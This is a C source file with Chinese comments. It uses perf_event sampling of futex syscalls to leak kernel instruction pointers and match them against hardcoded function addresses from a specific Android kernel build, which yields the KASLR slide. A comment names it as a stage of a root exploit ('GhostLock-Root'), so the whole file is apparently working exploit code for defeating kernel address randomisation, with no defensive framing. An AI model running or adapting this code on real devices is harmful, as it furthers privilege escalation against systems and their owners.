/* perf_slide3.c — 主线程循环 futex 采样，用 IP 匹配已知静态函数求 KASLR slide
 * 依据：refs/4.14-GhostLock-Root/src/g4_root_y7s.c [0] 阶段
 * 关键：采样对象必须是【活跃】线程，且执行确定在内核镜像里的 syscall (futex)
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/perf_event.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <unistd.h>

#define HW_PAGES 64

/* y76s.elf (PD2156_A_5.22.30) 的静态函数地址 */
static const struct { const char *name; uint64_t addr; uint64_t span; } known[] = {
  { "SyS_futex",                  0xffffff80083260d0ULL, 0x100 },
  { "do_futex",                   0xffffff8008321a8cULL, 0x400 },
  { "futex_wait",                 0xffffff8008323960ULL, 0x200 },
  { "futex_wait_queue_me",        0xffffff8008327304ULL, 0x300 },
  { "futex_wake",                 0xffffff8008323cd4ULL, 0x200 },
  { "core_sys_select",            0xffffff8008484fc4ULL, 0x300 },
  { "SyS_pselect6",               0xffffff8008485c34ULL, 0x100 },
  { "rt_mutex_adjust_prio_chain", 0xffffff80082c3208ULL, 0x800 },
  { "mm_init",                    0xffffff8008221eb4ULL, 0x200 },
};
#define NKNOWN ((int)(sizeof(known)/sizeof(known[0])))

static uint64_t ips[4096];
static int nips = 0;

int main(void) {
    struct perf_event_attr a;
    int fd, pgsz, i;
    void *ring;
    volatile struct perf_event_mmap_page *mp;
    unsigned char *base;
    uint64_t mask, tail = 0;
    int fw = 0x1234;

    memset(&a, 0, sizeof a);
    a.size = sizeof a;
    a.type = PERF_TYPE_SOFTWARE;
    a.config = PERF_COUNT_SW_CPU_CLOCK;
    a.sample_period = 2000;
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID | PERF_SAMPLE_REGS_INTR;
    a.sample_regs_intr = (1ULL << 31) | (1ULL << 32);
    a.exclude_kernel = 0;
    a.watermark = 1;
    a.wakeup_watermark = 1;

    fd = (int)syscall(__NR_perf_event_open, &a, 0, -1, -1, 0);
    if (fd < 0) { printf("SLIDE perf open errno=%d\n", errno); return 1; }
    pgsz = (int)sysconf(_SC_PAGESIZE);
    ring = mmap(NULL, (size_t)(1+HW_PAGES)*pgsz, PROT_READ|PROT_WRITE, MAP_SHARED, fd, 0);
    if (ring == MAP_FAILED) { printf("SLIDE mmap errno=%d\n", errno); return 1; }
    mp = (volatile struct perf_event_mmap_page *)ring;
    base = (unsigned char *)ring + pgsz;
    mask = (uint64_t)(HW_PAGES*pgsz - 1);

    for (i = 0; i < 200000 && nips < 3000; i++) {
        syscall(SYS_futex, &fw, 1 /*FUTEX_WAKE*/, 0, NULL, NULL, 0);  /* 立即返回，进 do_futex */
        if ((i & 63) != 0) continue;
        {
            uint64_t head;
            __sync_synchronize();
            head = mp->data_head;
            __sync_synchronize();
            while (tail != head) {
                uint64_t off = tail & mask, first;
                unsigned char rec[64];
                struct { uint32_t type; uint16_t misc; uint16_t size; } h;
                uint64_t ip, abi;
                first = (uint64_t)(HW_PAGES*pgsz) - off;
                if (first > sizeof(rec)) first = sizeof(rec);
                memcpy(rec, base + off, first);
                if (first < sizeof(rec)) memcpy(rec + first, base, sizeof(rec) - first);
                memcpy(&h, rec, sizeof h);
                if (h.size < 8 || h.size > sizeof(rec)) break;
                if (h.type == PERF_RECORD_SAMPLE && h.size >= 48) {
                    memcpy(&ip,  rec + 8, 8);
                    memcpy(&abi, rec + 24, 8);
                    if (abi == 2 && ip >= 0xFFFFFF8000000000ULL && nips < 4096)
                        ips[nips++] = ip;
                }
                tail += h.size;
            }
            mp->data_tail = tail;
        }
    }
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    munmap(ring, (1+HW_PAGES)*pgsz);
    close(fd);

    printf("SLIDE ips=%d\n", nips);
    for (i = 0; i < 6 && i < nips; i++)
        printf("SLIDE   ip[%d]=%#llx\n", i, (unsigned long long)ips[i]);
    if (!nips) return 2;

    {
        uint64_t best = 0; int best_hits = 0; uint64_t s; int k;
        for (s = 0; s < 0x4000000000ULL; s += 0x200000ULL) {
            int hits = 0;
            for (i = 0; i < nips; i++) {
                for (k = 0; k < NKNOWN; k++) {
                    uint64_t lo = known[k].addr + s;
                    if (ips[i] >= lo && ips[i] < lo + known[k].span) { hits++; break; }
                }
            }
            if (hits > best_hits) { best_hits = hits; best = s; }
        }
        printf("SLIDE best=%#llx hits=%d/%d\n",
               (unsigned long long)best, best_hits, nips);
        if (best_hits > 0) {
            for (k = 0; k < NKNOWN; k++) {
                int c = 0;
                uint64_t lo = known[k].addr + best;
                for (i = 0; i < nips; i++)
                    if (ips[i] >= lo && ips[i] < lo + known[k].span) c++;
                if (c) printf("SLIDE   %-30s hits=%d\n", known[k].name, c);
            }
        }
    }
    return 0;
}
